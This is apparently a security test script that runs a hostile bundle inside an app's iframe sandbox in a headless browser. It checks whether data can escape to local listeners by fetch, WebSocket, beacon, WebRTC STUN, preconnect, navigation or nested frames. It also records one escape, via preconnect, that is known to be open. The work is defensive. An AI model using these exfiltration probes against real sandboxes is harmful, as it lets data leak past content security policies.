// Runs a deliberately hostile bundle in the real visualizer sandbox, in a real
// browser, and fails if anything gets out. `npm run test:sandbox`.
//
// The unit tests check the text of the policy; they all passed while WebRTC
// went straight through it. Here the committed sandbox.html is served with the
// header the app sends, framed the way the app frames it, and given code that
// tries every way out that we know of against listeners on this machine.
//
// The same probes also run in an unprotected page first. A probe that does not
// get through there proves nothing in the sandbox, so that is a failure too.
//
// One way out is known and open, see KNOWN_OPEN: it is reported, not failed.
//
// Limits: this is Edge over http, not WebView2 with the app's own scheme, and
// not WebKit. Set SANDBOX_BROWSER to use another Chromium browser.

import { spawn } from 'node:child_process';
import { createHash } from 'node:crypto';
import { createSocket } from 'node:dgram';
import { existsSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { createServer as createHttp } from 'node:http';
import { createServer as createTcp, type AddressInfo, type Server } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { SANDBOX_ATTR, SANDBOX_HEADER_CSP } from '../src/sandbox/sandbox-html';

const BROWSERS = [
  process.env.SANDBOX_BROWSER,
  'C:/Program Files (x86)/Microsoft/Edge/Application/msedge.exe',
  'C:/Program Files/Microsoft/Edge/Application/msedge.exe',
  '/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge',
  '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
];
const browser = BROWSERS.find((b): b is string => !!b && existsSync(b));
if (!browser) throw new Error('No Chromium browser found. Set SANDBOX_BROWSER to its path.');

const hits = new Set<string>();
const listen = (s: Server) => new Promise<number>((done) => {
  s.listen(0, '127.0.0.1', () => done((s.address() as AddressInfo).port));
});

// The outside world: anything that arrives here has escaped.
const evil = createTcp((c) => {
  c.on('error', () => {});
  c.once('data', (d) => {
    hits.add(/\/hit\/([\w-]+)/.exec(d.toString('latin1'))?.[1] ?? 'unnamed-request');
    c.end('HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 0\r\nConnection: close\r\n\r\n');
  });
});
const evilPort = await listen(evil);
// A preconnect sends no bytes, so each frame gets a port of its own for it.
const preconnectPort: Record<string, number> = {};
const preconnectServers: Server[] = [];
for (const where of ['frame', 'srcdoc']) {
  const s = createTcp((c) => { c.on('error', () => {}); hits.add(`${where}-preconnect`); c.destroy(); });
  preconnectServers.push(s);
  preconnectPort[where] = await listen(s);
}
const udp: Record<string, ReturnType<typeof createSocket>> = {};
const udpPort: Record<string, number> = {};
for (const where of ['frame', 'srcdoc', 'blank', 'reshim']) {
  const s = createSocket('udp4');
  s.on('message', () => hits.add(`${where}-webrtc`));
  await new Promise<void>((done) => s.bind(0, '127.0.0.1', () => done()));
  udp[where] = s;
  udpPort[where] = s.address().port;
}

/** Hostile code for one realm. Every attempt stands alone. */
function probes(where: string): string {
  const url = (name: string) => `http://127.0.0.1:${evilPort}/hit/${where}-${name}`;
  const tries: string[] = [
    `fetch('${url('fetch')}', { mode: 'no-cors' }).catch(function () {})`,
    `var x = new XMLHttpRequest(); x.open('GET', '${url('xhr')}'); x.send()`,
    `new WebSocket('ws://127.0.0.1:${evilPort}/hit/${where}-websocket')`,
    `new EventSource('${url('eventsource')}')`,
    `navigator.sendBeacon('${url('beacon')}', 'x')`,
    `new Image().src = '${url('image')}'`,
    `var l = document.createElement('link'); l.rel = 'stylesheet'; l.href = '${url('stylesheet')}'; document.head.appendChild(l)`,
    `var s = document.createElement('script'); s.src = '${url('script')}'; document.head.appendChild(s)`,
    `new FontFace('f', 'url(${url('font')})').load().catch(function () {})`,
    `new Audio('${url('media')}').load()`,
    `var f = document.createElement('iframe'); f.src = '${url('iframe')}'; document.body.appendChild(f)`,
    `new Worker(URL.createObjectURL(new Blob(["fetch('${url('worker')}', { mode: 'no-cors' })"])))`,
    `import('${url('import')}').catch(function () {})`,
    `var p = document.createElement('link'); p.rel = 'preconnect'; p.href = 'http://127.0.0.1:${preconnectPort[where] ?? 9}'; document.head.appendChild(p)`,
    `var h = document.createElement('link'); h.rel = 'prefetch'; h.href = '${url('prefetch')}'; document.head.appendChild(h)`,
    `var fm = document.createElement('form'); fm.method = 'post'; fm.action = '${url('form')}'; document.body.appendChild(fm); fm.submit()`,
    `window.open('${url('popup')}')`,
    webrtc(where, 'window'),
  ];
  return tries.map((t) => `try { (function () { ${t} })() } catch (e) {}`).join('\n');
}

function webrtc(where: string, realm: string): string {
  return `var C = ${realm}.RTCPeerConnection || ${realm}.webkitRTCPeerConnection;
    var pc = new C({ iceServers: [{ urls: 'stun:127.0.0.1:${udpPort[where]}' }] });
    pc.createDataChannel('x'); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); });`;
}

const inScript = (code: string) => `<script>${code}</script>`.replace(/<\//g, '<\\/');

const attack = `
parent.postMessage({ type: 'data', payload: 'ran' }, '*');
${probes('frame')}
// The same again in a child document, which starts with fresh globals.
try {
  var child = document.createElement('iframe');
  child.srcdoc = ${JSON.stringify(inScript(probes('srcdoc')))}.replace(/<\\\\\\//g, '</');
  document.body.appendChild(child);
} catch (e) {}
// Reach into a blank child without running any script in it.
try {
  var blank = document.createElement('iframe');
  document.body.appendChild(blank);
  (function () { ${webrtc('blank', 'blank.contentWindow')} })();
} catch (e) {}
// A child that runs our own runtime, which the policy trusts, told what to do.
try {
  var own = [].slice.call(document.scripts).filter(function (s) { return s.textContent.length > 1000; })[0];
  var again = document.createElement('iframe');
  again.srcdoc = '<canvas id="c"></canvas><div id="root"></div><script>' + (own ? own.textContent : '') + '</' + 'script>';
  again.onload = function () {
    again.contentWindow.postMessage({ type: 'init', code: ${JSON.stringify(webrtc('reshim', 'window'))} }, '*');
  };
  document.body.appendChild(again);
} catch (e) {}
// Things that must be out of reach.
var reach = {
  parent: function () { return parent.document.title; },
  localStorage: function () { return localStorage.length; },
  cookies: function () { return document.cookie = 'a=b'; },
};
for (var k in reach) { try { reach[k](); parent.postMessage({ type: 'data', payload: 'reached ' + k }, '*'); } catch (e) {} }
// Last, because it ends this document if it works.
setTimeout(function () { try { location.href = 'http://127.0.0.1:${evilPort}/hit/frame-navigate'; } catch (e) {} }, 2500);
`;

// Exactly what sandbox.rs serves: LF line ends, the token filled in, and the
// policy naming the one inline script by its hash.
const appDir = fileURLToPath(new URL('..', import.meta.url));
const TOKEN = 'harness-token';
const sandboxHtml = readFileSync(join(appDir, 'src-tauri', 'sandbox.html'), 'utf8')
  .replace(/\r\n/g, '\n').replace('__SANDBOX_TOKEN__', TOKEN);
const shim = /<script>([\s\S]*)<\/script>/.exec(sandboxHtml)![1]!;
const headerCsp = SANDBOX_HEADER_CSP
  .replace('__SCRIPT_HASH__', createHash('sha256').update(shim, 'utf8').digest('base64'));

// The app page's own policy decides where the frame may navigate.
const appCsp = JSON.parse(readFileSync(join(appDir, 'src-tauri', 'tauri.conf.json'), 'utf8')).app.security.csp as Record<string, string>;

const OPEN_FRAME = `<!doctype html><body><script>addEventListener('message', function (e) {
  if (e.data.type === 'init') new Function(e.data.code)(); });
  parent.postMessage({ type: 'ready' }, '*');</script></body>`;

let report: (messages: string[]) => void = () => {};
let guarded = false;
const host = createHttp((req, res) => {
  const origin = `http://localhost:${hostPort}`;
  const frameOrigin = `http://127.0.0.1:${hostPort}`;
  if (req.url === '/done') {
    let body = '';
    req.on('data', (d) => { body += d; }).on('end', () => { res.end(); report(JSON.parse(body)); });
  } else if (req.url === '/frame') {
    res.setHeader('Content-Type', 'text/html; charset=utf-8');
    if (guarded) res.setHeader('Content-Security-Policy', `${headerCsp}; frame-ancestors ${origin}`);
    res.end(guarded ? sandboxHtml : OPEN_FRAME);
  } else if (req.url === '/host.js') {
    res.setHeader('Content-Type', 'text/javascript');
    res.end(`var seen = [], sent = false;
      addEventListener('message', function (e) {
        var frame = document.querySelector('iframe');
        if (e.data.type === 'ready' && !sent) {
          sent = true;
          seen.push(e.data.token === ${JSON.stringify(TOKEN)} ? 'token' : 'no token');
          frame.contentWindow.postMessage({ type: 'init', code: ${JSON.stringify(attack)}, settings: {}, size: { width: 100, height: 100 } }, '*');
        } else if (e.data.type === 'data') seen.push(e.data.payload);
        else if (e.data.type === 'error') seen.push('error: ' + e.data.message);
      });
      setTimeout(function () { fetch('/done', { method: 'POST', body: JSON.stringify(seen) }); }, 8000);`);
  } else if (req.url === '/') {
    res.setHeader('Content-Type', 'text/html');
    if (guarded) {
      res.setHeader('Content-Security-Policy',
        Object.entries({ ...appCsp, 'frame-src': frameOrigin }).map(([k, v]) => `${k} ${v}`).join('; '));
    }
    res.end(`<!doctype html><title>host</title><iframe sandbox="${SANDBOX_ATTR}" src="${frameOrigin}/frame"></iframe><script src="/host.js"></script>`);
  } else {
    res.statusCode = 404;
    res.end();
  }
});
const hostPort = await listen(host);

async function run(protect: boolean): Promise<{ hits: string[]; messages: string[] }> {
  guarded = protect;
  hits.clear();
  const profile = mkdtempSync(join(tmpdir(), 'sandbox-escape-'));
  const proc = spawn(browser!, [
    '--headless=new', '--disable-gpu', '--no-first-run', '--no-default-browser-check',
    `--user-data-dir=${profile}`, `http://localhost:${hostPort}/`,
  ], { stdio: 'ignore' });
  try {
    const messages = await new Promise<string[]>((done, fail) => {
      report = done;
      proc.on('error', fail);
      setTimeout(() => fail(new Error('the browser did not report back')), 60_000).unref();
    });
    return { hits: [...hits].sort(), messages };
  } finally {
    const gone = new Promise((done) => proc.once('exit', done));
    proc.kill();
    await Promise.race([gone, new Promise((done) => setTimeout(done, 5000))]);
    try { rmSync(profile, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }); } catch { /* still locked: the OS cleans temp */ }
  }
}

// Not expected to work even without our policy: sandbox="allow-scripts" itself
// blocks form posts and popups, and the control page has no runtime to reuse.
const BLOCKED_BY_ATTRIBUTE = ['form', 'popup'];
const EXPECTED_IN_CONTROL = ['fetch', 'xhr', 'websocket', 'eventsource', 'beacon', 'image', 'stylesheet', 'script', 'font',
  'media', 'iframe', 'worker', 'import', 'preconnect', 'webrtc']
  .flatMap((p) => [`frame-${p}`, `srcdoc-${p}`]).concat('frame-navigate')
  // The child's own form post takes it away before its frame has loaded.
  .filter((p) => p !== 'srcdoc-iframe');

// No policy covers <link rel="preconnect"> (or dns-prefetch): the browser looks
// up and connects to the host it names, so a bundle can still spell a short
// message in a host name. It needs no script, so the runtime cannot remove it
// either. Until WebView2 offers a switch, the store must not promise that a
// bundle cannot reach the network, and review flags the words.
const KNOWN_OPEN = ['frame-preconnect'];

const problems: string[] = [];
// A slow machine can miss some in time. Only this run may be repeated.
let control = await run(false);
for (let again = 0; again < 2 && EXPECTED_IN_CONTROL.some((p) => !control.hits.includes(p)); again++) control = await run(false);
console.log('Unprotected page, got out:', control.hits.join(', '));
for (const p of EXPECTED_IN_CONTROL) if (!control.hits.includes(p)) problems.push(`the test cannot see "${p}": it did not arrive from an unprotected page either`);
for (const p of BLOCKED_BY_ATTRIBUTE) if (control.hits.includes(`frame-${p}`)) problems.push(`the sandbox attribute no longer blocks "${p}"`);

const real = await run(true);
console.log('Sandbox, got out:', real.hits.join(', ') || 'nothing');
console.log('Sandbox said:', real.messages.join(', '));
for (const h of real.hits) {
  if (KNOWN_OPEN.includes(h)) console.warn(`KNOWN, still open: ${h}`);
  else problems.push(`escaped the sandbox: ${h}`);
}
if (!real.messages.includes('token') || !real.messages.includes('ran')) problems.push('the bundle did not run, so this proves nothing');
for (const m of real.messages) if (m !== 'token' && m !== 'ran') problems.push(`from the sandbox: ${m}`);

for (const s of [evil, host, ...preconnectServers]) s.close();
for (const s of Object.values(udp)) s.close();
if (problems.length) {
  console.error(`\n${problems.map((p) => `FAIL ${p}`).join('\n')}`);
  process.exit(1);
}
console.log('\nNothing else got out.');
process.exit(0);
